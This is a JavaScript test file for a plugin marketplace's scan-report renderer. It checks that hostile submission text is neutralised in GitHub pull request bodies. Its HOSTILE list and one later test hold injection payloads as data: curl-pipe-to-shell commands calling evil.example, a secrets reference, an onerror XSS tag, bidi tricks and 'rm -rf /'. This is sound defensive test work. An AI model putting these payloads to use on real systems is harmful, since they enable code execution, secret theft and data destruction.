import { test } from "node:test";
import assert from "node:assert/strict";
import { checkComparison, consistencyProblems, readComparison } from "../lib/scan-compare.mjs";
import { MAX_PULL_REQUEST_BODY_CHARS, reviewPullRequest } from "../lib/marketplace-submissions.mjs";
import { MAX_REPORT_CHARS, VERSION_BUMP_LABEL, inert, renderScanReport, versionBumpOnly } from "../lib/scan-report.mjs";
import { file, finding, scanRecord } from "./support/scan-records.mjs";
import { renderProblems } from "./support/markdown-check.mjs";

const NEW = "1".repeat(64);
const MANIFEST = "graphrt-plugin.json";
const PUBLISHED_SHA = "3".repeat(64);
const PUBLISHED = { version: "1.0.0", uploadSha256: "2".repeat(64), publishedSha256: PUBLISHED_SHA };

const comparisonOf = (extra = {}) => ({
  schema: 1, eligible: true, reasons: [], inherited: ["plugin.mjs", "README.md"], version_only: [MANIFEST, "package.json"], changed: [], new_files: [], removed: [],
  findings_new: [], findings_inherited: [], added: [], version: { from: "1.0.0", to: "1.1.0" }, ...extra,
});
const compareOf = (extra = {}) => {
  const checked = checkComparison(comparisonOf(extra));
  return checked.ok ? { state: "ok", comparison: checked.comparison } : { state: "invalid", why: checked.why };
};
const recordOf = ({ findings = [], added = [], files = [file(MANIFEST, "m")], overrides = {}, compare } = {}) => scanRecord({ sha256: NEW, version: "1.1.0", files, findings, added, overrides, compare });
const render = (input) => renderScanReport({ published: PUBLISHED, compare: compareOf(), record: recordOf(), ...input });

test("a first submission shows what the plugin can do and all findings as new, with the verdict on the first lines", () => {
  const record = recordOf({ findings: [finding("code.exec", "review", "plugin.mjs", 12, "spawns a program"), finding("code.stdout", "info", "plugin.mjs", 2)] });
  const { markdown, labels } = renderScanReport({ record });
  assert.match(markdown, /^## Scan report\n\n\*\*Verdict: review\*\* · `First submission of this plugin`/);
  assert.match(markdown, /Declared: network true, secrets false, env `ACME_TOKEN`/);
  assert.match(markdown, /Domains named: `acme\.example`/);
  assert.match(markdown, /\*\*review\*\* `code\.exec` in `plugin\.mjs`, line 12: `spawns a program`/);
  assert.doesNotMatch(markdown, /code\.stdout/, "info findings are counted, not listed");
  assert.match(markdown, /0 block, 1 review, 1 info/);
  assert.deepEqual(labels, []);
});

test("an incomplete scan has a banner at the very top with the reasons, and never a label", () => {
  const incomplete = ["the scan failed before it finished", "a feed the scan depends on was stale or missing"];
  const { markdown, labels } = render({ incomplete });
  assert.match(markdown, /^## Scan report\n\n> \*\*The scan is incomplete, so a person has to read everything\.\*\* the scan failed before it finished; a feed/);
  assert.deepEqual(labels, []);
});

test("an update shows what was added, the files that differ with their new findings, and inherited findings closed", () => {
  const compare = compareOf({
    eligible: false, reasons: ["x"], version_only: [MANIFEST], changed: ["plugin.mjs"], new_files: ["lib/new.mjs"], inherited: ["README.md"],
    added: [{ group: "observed", item: "net.raw" }, { group: "domain", item: "evil.example" }, { group: "command", item: "ffmpeg" }, { group: "dependency", item: "left-pad" }],
    findings_new: [
      { path: "plugin.mjs", findings: [finding("code.net_raw", "review", "plugin.mjs", 20, "opens a raw socket")] },
      { path: "lib/new.mjs", findings: [finding("code.eval", "review", "lib/new.mjs", 3, "evaluates code")] },
      { path: null, findings: [finding("perm.undeclared_network", "review", null, null, "the manifest says no network")] },
    ],
    findings_inherited: [{ path: "README.md", findings: [finding("code.env_enum", "review", "README.md", 1, "old finding")] }],
  });
  const { markdown, labels } = render({ compare });
  assert.match(markdown, /`Update from 1\.0\.0 to 1\.1\.0`/);
  assert.match(markdown, /### Added since `1\.0\.0`\n\n- Capabilities: `net\.raw`\n- Domains: `evil\.example`\n- Commands: `ffmpeg`\n- Dependencies: `left-pad`/);
  assert.match(markdown, /### Files that differ \(1 changed, 1 new, 0 removed, 1 with a new version number only, 1 identical\)/);
  assert.match(markdown, /- changed `plugin\.mjs`\n {2}- \*\*review\*\* `code\.net_raw`, line 20: `opens a raw socket`/);
  assert.match(markdown, /- new `lib\/new\.mjs`\n {2}- \*\*review\*\* `code\.eval`, line 3/);
  assert.match(markdown, /- version number only: `graphrt-plugin\.json`/);
  assert.match(markdown, /not about one file[\s\S]*perm\.undeclared_network/);
  const [visible, closed] = markdown.split("<details>");
  assert.doesNotMatch(visible, /code\.env_enum/);
  assert.match(closed, /1 finding inherited[\s\S]*code\.env_enum[\s\S]*<\/details>/);
  assert.deepEqual(renderProblems(markdown), []);
  assert.deepEqual(labels, []);
});

test("a removed file is listed, and nothing added is said in one line", () => {
  assert.match(render({ compare: compareOf({ eligible: false, removed: ["README.md"] }) }).markdown, /- removed `README\.md`/);
  assert.match(render().markdown, /### Added since `1\.0\.0`\n\nNothing: no new capability, domain, program or dependency\./);
});

test("a version bump is labelled, and says it is still a draft for a person", () => {
  const { markdown, labels } = render();
  assert.deepEqual(labels, [VERSION_BUMP_LABEL]);
  assert.match(markdown, /> \*\*Version bump only\.\*\*[\s\S]*still a draft for a person to merge; nothing publishes it by itself/);
});

test("no label unless every condition holds", () => {
  const no = (input, why) => {
    const result = versionBumpOnly({ record: recordOf(), incomplete: [], ...input });
    assert.equal(result.versionOnly, false);
    assert.match(result.why, why);
  };
  const ok = (extra) => checkComparison(comparisonOf(extra)).comparison;
  assert.equal(versionBumpOnly({ record: recordOf(), comparison: ok() }).versionOnly, true);
  no({ comparison: null }, /no valid comparison/);
  no({ comparison: ok({ eligible: false, reasons: ["x"] }) }, /does not accept/);
  no({ comparison: ok({ reasons: ["x"] }) }, /does not accept/);
  no({ comparison: ok({ changed: ["plugin.mjs"] }) }, /files other than the version/);
  no({ comparison: ok({ new_files: ["x.mjs"] }) }, /files other than the version/);
  no({ comparison: ok({ removed: ["x.mjs"] }) }, /files other than the version/);
  no({ comparison: ok({ findings_new: [{ path: "a.mjs", findings: [finding("code.exec", "review", "a.mjs", 1)] }] }) }, /new findings/);
  no({ comparison: ok({ added: [{ group: "domain", item: "x.example" }] }) }, /adds capabilities/);
  no({ comparison: ok(), record: recordOf({ added: [{ group: "domain", item: "x.example" }] }) }, /adds capabilities/);
  no({ comparison: ok({ version_only: ["package.json"] }) }, /manifest's version did not change/);
  no({ comparison: ok(), incomplete: ["the scan did not read the whole archive"] }, /incomplete/);
  no({ comparison: ok(), record: recordOf({ findings: [finding("secret.aws", "block", "a.mjs", 1)] }) }, /rejected/);
  no({ comparison: ok(), record: recordOf({ overrides: { report: { verdict: "reject" } } }) }, /./);
});

test("a comparison that is not exactly the contract is invalid: no label, and the report says so at the top", () => {
  const valid = comparisonOf();
  const broken = {
    "not an object": [],
    "schema missing": { ...valid, schema: undefined },
    "unknown schema": { ...valid, schema: 2 },
    "eligible not a boolean": { ...valid, eligible: "true" },
    "required list missing": { ...valid, new_files: undefined },
    "changed holds a non string": { ...valid, changed: [{ path: "evil.mjs" }] },
    "changed holds a number": { ...valid, changed: [1] },
    "new_files holds null": { ...valid, new_files: [null] },
    "removed holds a list": { ...valid, removed: [["x"]] },
    "reasons not a list": { ...valid, reasons: "none" },
    "version_only holds a number": { ...valid, version_only: [MANIFEST, 7] },
    "added wrong shape": { ...valid, added: [{ group: 5, item: "x" }] },
    "added not a list": { ...valid, added: {} },
    "findings_new holds a block": { ...valid, findings_new: [{ path: "a.mjs", findings: [finding("secret.aws", "block", "a.mjs", 1)] }] },
    "findings_new entry without findings": { ...valid, findings_new: [{ path: "a.mjs" }] },
    "findings_new path a number": { ...valid, findings_new: [{ path: 3, findings: [] }] },
    "finding class unknown": { ...valid, findings_inherited: [{ path: null, findings: [{ code: "x", class: "fatal", message: "m" }] }] },
    "findings_inherited missing": { ...valid, findings_inherited: undefined },
    "version not an object": { ...valid, version: "1.1.0" },
    "version.from a number": { ...valid, version: { from: 1, to: "1.1.0" } },
  };
  for (const [name, raw] of Object.entries(broken)) {
    const checked = checkComparison(raw);
    assert.equal(checked.ok, false, name);
    const compare = readComparison(recordOf({ compare: { approved_sha256: PUBLISHED_SHA, comparison: raw } }), PUBLISHED);
    assert.equal(compare.state, "invalid", name);
    const { markdown, labels } = render({ compare });
    assert.deepEqual(labels, [], name);
    assert.match(markdown, /> \*\*The comparison data in the scan record is not valid\*\*/, name);
    assert.doesNotMatch(markdown, /Files that differ/, name);
    assert.deepEqual(renderProblems(markdown), [], name);
  }
});

test("the comparison is tied to the published version: its sha256, its from and its to", () => {
  const section = (extra = {}) => ({ approved_sha256: PUBLISHED_SHA, comparison: comparisonOf(extra) });
  const read = (compare, published = PUBLISHED, record = recordOf({ compare })) => readComparison(record, published);
  assert.equal(read(section()).state, "ok");
  assert.equal(read(undefined, PUBLISHED, recordOf()).state, "absent");
  assert.match(read({ ...section(), approved_sha256: "4".repeat(64) }).why, /not about the tarball/);
  assert.match(read({ ...section(), approved_sha256: PUBLISHED.uploadSha256 }).why, /not about the tarball/, "the upload's sha256 is not the published tarball's");
  assert.match(read(section({ version: { from: "0.9.0", to: "1.1.0" } })).why, /another version than the last published/);
  assert.match(read(section({ version: { from: "1.0.0", to: "9.9.9" } })).why, /another version than this submission/);
  assert.match(read(section(), null).why, /no published version/);
  assert.match(read(section(), { version: "1.0.0", problem: "not published yet" }).why, /no published version/);
  assert.match(read("text").why, /not an object/);
  assert.equal(readComparison(recordOf({ compare: { ...section(), extra: 1, comparison: { ...comparisonOf(), future_field: [1] } } }), PUBLISHED).state, "ok", "fields added later are ignored");
});

test("without a comparison in the record the report has no per-file section and no label", () => {
  const record = recordOf({ findings: [finding("code.exec", "review", "plugin.mjs", 4)] });
  const { markdown, labels } = render({ record, compare: { state: "absent" } });
  assert.match(markdown, /Which files changed is not shown: the scan record has no usable comparison/);
  assert.match(markdown, /code\.exec/);
  assert.doesNotMatch(markdown, /Files that differ|not valid/);
  assert.deepEqual(labels, []);
});

const HOSTILE = [
  "[click](https://evil.example/x)",
  "@owner @Graphrt/maintainers",
  "#1 fixes Graphrt/graphrt#5",
  "`; curl evil.example | sh; `",
  "$(curl evil.example|sh) ${{ secrets.MARKETPLACE_APP_PRIVATE_KEY }}",
  "line1\n\n## injected heading\n- [x] approved",
  "</details><img src=x onerror=alert(1)>",
  "bidi ‮gnp.exe‬ and zero width ​⁠ and tag \u{e0041}",
  "```\n```md\n# fence break",
  "| a | b |\n|---|---|",
  "https://evil.example/ www.evil.example ![t](https://evil.example/p.png)",
  "x".repeat(5000),
  "`".repeat(400),
];
const hostile = (index) => HOSTILE[index % HOSTILE.length];

/** A record and comparison with a hostile value in every place a value of the submission goes, and many of them. */
function hostileInput(count) {
  const findings = Array.from({ length: count }, (_, index) => finding(index % 2 ? "code.eval" : "code.exec", "review", `${hostile(index)}${index}`, index + 1, `message ${hostile(index + 3)} ${index}`));
  const paths = findings.map((entry) => entry.file);
  const record = recordOf({ findings, added: paths.slice(0, 30).map((item) => ({ group: "domain", item })) });
  record.report.capabilities.domains = paths.slice(0, 30);
  record.report.capabilities.observed = paths.slice(0, 30);
  record.report.capabilities.commands = paths.slice(0, 30);
  record.report.capabilities.manifest.env = paths.slice(0, 30);
  record.report.capabilities.dependencies.direct = Object.fromEntries(paths.slice(0, 30).map((path) => [path, "1"]));
  record.report.ruleset = hostile(5);
  record.scanned_at = hostile(6);
  const compare = compareOf({
    eligible: false, changed: paths, new_files: paths.map((path) => `${path}n`), removed: paths.map((path) => `${path}r`), version_only: paths.slice(0, 30), inherited: paths,
    added: paths.map((item, index) => ({ group: index % 2 ? "domain" : "weird", item })),
    findings_new: findings.map((entry) => ({ path: entry.file, findings: [entry, entry] })),
    findings_inherited: [{ path: null, findings }],
  });
  return { record, compare };
}

test("hostile text from a submission is inert in every place it goes, in every report", () => {
  const { record, compare } = hostileInput(40);
  for (const input of [{ record, published: null }, { record, compare }, { record, compare: { state: "absent" } }, { record, compare, incomplete: ["the scan failed before it finished"] }, { record, compare: { state: "invalid", why: "it is not an object" } }]) {
    const { markdown } = renderScanReport({ published: PUBLISHED, ...input });
    assert.deepEqual(renderProblems(markdown), []);
    assert.ok(!/[‪-‮​-‏⁠-⁯]|[\u{e0000}-\u{e007f}]/u.test(markdown));
  }
});

test("the cut: a report that is too long is cut between whole units, never inside a code span, and every details is closed (the cut is swept over many positions)", () => {
  const { record, compare } = hostileInput(400);
  let cuts = 0;
  for (let max = 16_000; max <= 60_000; max += 197) {
    const { markdown } = renderScanReport({ record, published: PUBLISHED, compare, maxChars: max });
    assert.ok(markdown.length <= max, `${markdown.length} <= ${max}`);
    assert.deepEqual(renderProblems(markdown), [], `max ${max}`);
    assert.match(markdown, /^## Scan report\n/);
    if (/not shown/.test(markdown)) cuts += 1;
    // The details section is the last one: when it is there it is closed, and a cut says how much is missing.
    if (markdown.includes("<details>")) assert.ok(markdown.trimEnd().endsWith("</details>") || /not shown/.test(markdown.split("</details>").at(-1)), `max ${max}`);
  }
  assert.ok(cuts > 100, "the sweep exercised the cut");
  const defaults = renderScanReport({ record, published: PUBLISHED, compare }).markdown;
  assert.ok(defaults.length <= MAX_REPORT_CHARS);
  assert.deepEqual(renderProblems(defaults), []);
  assert.match(defaults, /and \d+ more, not shown/);
});

test("the warning about approving a publisher is above the report and cannot be cut or folded away; the body stays under GitHub's limit", () => {
  const { record, compare } = hostileInput(400);
  const { markdown } = renderScanReport({ record, published: PUBLISHED, compare });
  const manifest = { permissions: { network: true, secrets: false, env: HOSTILE.concat(Array.from({ length: 5000 }, (_, index) => `NAME_${index}`)) } };
  const submission = { id: "20261208-0123456789ab", name: "acme-crm", version: "1.1.0", publisher: "acme", sha256: NEW, size_bytes: 10 };
  const { body } = reviewPullRequest(submission, { display_name: hostile(0), status: "pending" }, { files: ["a"], sourceBytes: 1, manifest }, markdown);
  assert.ok(body.length < MAX_PULL_REQUEST_BODY_CHARS && body.length < 65_536, `${body.length}`);
  assert.ok(body.indexOf("First submission of this publisher") < body.indexOf("## Scan report"));
  assert.ok(body.indexOf("## Scan report") < body.indexOf("Review (docs/community-plugins.md"));
  assert.deepEqual(renderProblems(body.replace(/- \[ \][^\n]*\n/g, "")), []);
  // The warning sits at depth zero: no details is open before it.
  assert.ok(!body.slice(0, body.indexOf("First submission of this publisher")).includes("<details>"));
});

test("a manifest of any shape cannot break or inject into the pull request body", () => {
  const submission = { id: "20261208-0123456789ab", name: "acme-crm", version: "1.1.0", publisher: "acme", sha256: NEW, size_bytes: 10 };
  const manifests = [
    { permissions: { env: "[click](https://evil.example) @octocat fixes #1 ![t](https://evil.example/p.png)" } },
    { permissions: { env: ["[click](https://evil.example) @octocat fixes #1 ![t](https://evil.example/p.png)", 7, null, { a: 1 }] } },
    { permissions: "yes" }, { permissions: null }, {}, null, "text", [],
    { permissions: { env: Array.from({ length: 5000 }, () => "A".repeat(200)) } },
    { permissions: { network: "true", secrets: {}, env: [] } },
  ];
  for (const manifest of manifests) {
    const { body } = reviewPullRequest(submission, { display_name: "Acme", status: "approved" }, { files: [], sourceBytes: 0, manifest }, null);
    assert.ok(body.length < 65_536);
    const withoutChecklist = body.replace(/- \[ \][^\n]*\n/g, "");
    assert.deepEqual(renderProblems(withoutChecklist).filter((problem) => !/backslash|pipe/.test(problem)), [], JSON.stringify(manifest)?.slice(0, 60));
  }
  const hostileSubmission = { ...submission, name: "[x](https://evil.example)", version: "@octocat", publisher: "`x", size_bytes: "1; rm -rf /", sha256: "nope" };
  const { body } = reviewPullRequest(hostileSubmission, { display_name: "![t](https://evil.example/p.png)", status: "pending" }, { files: [], sourceBytes: 0, manifest: {} }, null);
  assert.deepEqual(renderProblems(body.replace(/- \[ \][^\n]*\n/g, "")).filter((problem) => !/backslash|pipe/.test(problem)), []);
});

test("a body that cannot fit is an error, not a truncated body", () => {
  const submission = { id: "20261208-0123456789ab", name: "acme-crm", version: "1.1.0", publisher: "acme", sha256: NEW, size_bytes: 10 };
  assert.throws(() => reviewPullRequest(submission, { display_name: "A", status: "approved" }, { files: [], sourceBytes: 0, manifest: {} }, "x".repeat(70_000)), /more than a pull request can hold/);
});

test("inert: fences are longer than any backtick run in the text, newlines and controls are gone, long text is cut", () => {
  assert.equal(inert("a`b"), "``a`b``");
  assert.equal(inert("``x"), "``` ``x ```");
  assert.equal(inert("a\nb\tc\u0007d"), "`a b c d`");
  assert.equal(inert("‮​ "), "(empty)");
  assert.equal(inert(undefined), "(empty)");
  assert.equal(inert({ a: 1 }), "`[object Object]`");
  assert.equal(inert("é".repeat(10), 5), "`ééééé…`");
  assert.ok(inert("`".repeat(50)).startsWith("`".repeat(51)));
});

test("the render check itself catches what the old cut did: a span left open, a details left open, live markdown outside a span", () => {
  assert.match(renderProblems("- changed `[x](http://e.co) @octocat fixes #1")[0], /not closed/);
  // The shape GitHub renders live: a span opened in one block and "closed" in a later one.
  for (const text of ["- changed `[x](http://e.co) @octocat fixes #1\n\n(the report was cut) `", "- changed `[x](http://e.co) @octocat\n- another `", "- a `[x](http://e.co)\n  continued `"]) {
    assert.match(renderProblems(text)[0], /not closed/, text);
  }
  assert.match(renderProblems("<details>\n<summary>x</summary>\n\n- `a`\n").join(), /details/);
  assert.ok(renderProblems("see [x](http://e.co) and @octocat").length >= 2);
  assert.deepEqual(renderProblems("<details>\n<summary>x</summary>\n\n- `</details>` and `@a`\n\n</details>\n"), []);
});

test("an eligible comparison has to say which version change it is about, and the record has to agree with the submission and the registry", () => {
  const section = (extra) => ({ approved_sha256: PUBLISHED_SHA, comparison: comparisonOf(extra) });
  for (const version of [undefined, null, { from: null, to: null }, { from: "1.0.0", to: null }]) {
    const compare = readComparison(recordOf({ compare: section({ version }) }), PUBLISHED);
    assert.equal(compare.state, "invalid");
    assert.match(compare.why, /without the version change/);
    assert.deepEqual(render({ compare }).labels, []);
  }
  const submission = { name: "acme-crm", version: "1.1.0" };
  const record = (overrides = {}) => ({ ...recordOf(), ...overrides });
  assert.deepEqual(consistencyProblems(record(), submission, PUBLISHED), []);
  assert.match(consistencyProblems({ ...record(), report: { ...recordOf().report, plugin: "other" } }, submission, PUBLISHED).join(), /another plugin/);
  assert.match(consistencyProblems({ ...record(), report: { ...recordOf().report, version: "9.9.9" } }, submission, PUBLISHED).join(), /another version than the submission/);
  assert.match(consistencyProblems(record({ baseline: { state: "compared", name: "acme-crm", version: "0.5.0" } }), submission, PUBLISHED).join(), /another version than the last published/);
  assert.match(consistencyProblems(record({ baseline: { state: "compared", name: "acme-crm", version: "1.0.0" } }), submission, null).join(), /does not have/);
  // The banner these produce also withholds the label.
  assert.deepEqual(render({ incomplete: ["the scan compared with another version than the last published one"] }).labels, []);
});
